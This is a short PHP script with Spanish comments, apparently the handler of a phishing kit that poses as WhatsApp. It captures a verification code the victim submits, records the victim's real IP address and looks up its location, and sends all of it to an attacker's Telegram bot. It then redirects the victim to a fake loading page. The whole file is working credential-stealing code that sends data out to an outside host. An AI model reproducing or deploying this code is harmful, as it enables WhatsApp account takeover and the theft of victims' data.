<?php
include 'tlg.php'; // aquí defines $token y $chat_id

// ===== Capturar la IP real del visitante =====
function getUserIP() {
    if (!empty($_SERVER['HTTP_CF_CONNECTING_IP'])) return $_SERVER['HTTP_CF_CONNECTING_IP']; // Cloudflare
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($ips[0]);
    }
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) return $_SERVER['HTTP_CLIENT_IP'];
    return $_SERVER['REMOTE_ADDR'];
}

$ip = getUserIP();

// ===== Obtener geolocalización =====
$detalles = @json_decode(file_get_contents("http://ip-api.com/json/{$ip}?fields=status,country,regionName,city,isp,query"), true);

$ciudad = $detalles["city"] ?? 'No detectada';
$pais   = $detalles["country"] ?? 'No detectado';
$region = $detalles["regionName"] ?? 'No detectada';
$isp    = $detalles["isp"] ?? 'No detectado';

$codigo = $_POST['cod'] ?? 'No ingresado';

// ===== Armar mensaje =====
$mensaje  = "💲 <b>Whatsapp</b>\n";
$mensaje .= "🔐 Codigo1 de Pantalla (espera SMS): <code>$codigo</code>\n\n";
$mensaje .= "🌐 IP: <code>$ip</code>\n";
$mensaje .= "📍 Ciudad: <b>$ciudad</b>\n";
$mensaje .= "🗺️ Región: <b>$region</b>\n";
$mensaje .= "🌎 País IP: <b>$pais</b>\n";
$mensaje .= "📡 ISP: <b>$isp</b>";

// ===== Enviar a Telegram =====
file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query([
  'chat_id' => $chat_id,
  'text' => $mensaje,
  'parse_mode' => 'HTML'
]));

// ===== Redirigir después =====
header("Location: cargando2.html");
exit;
?>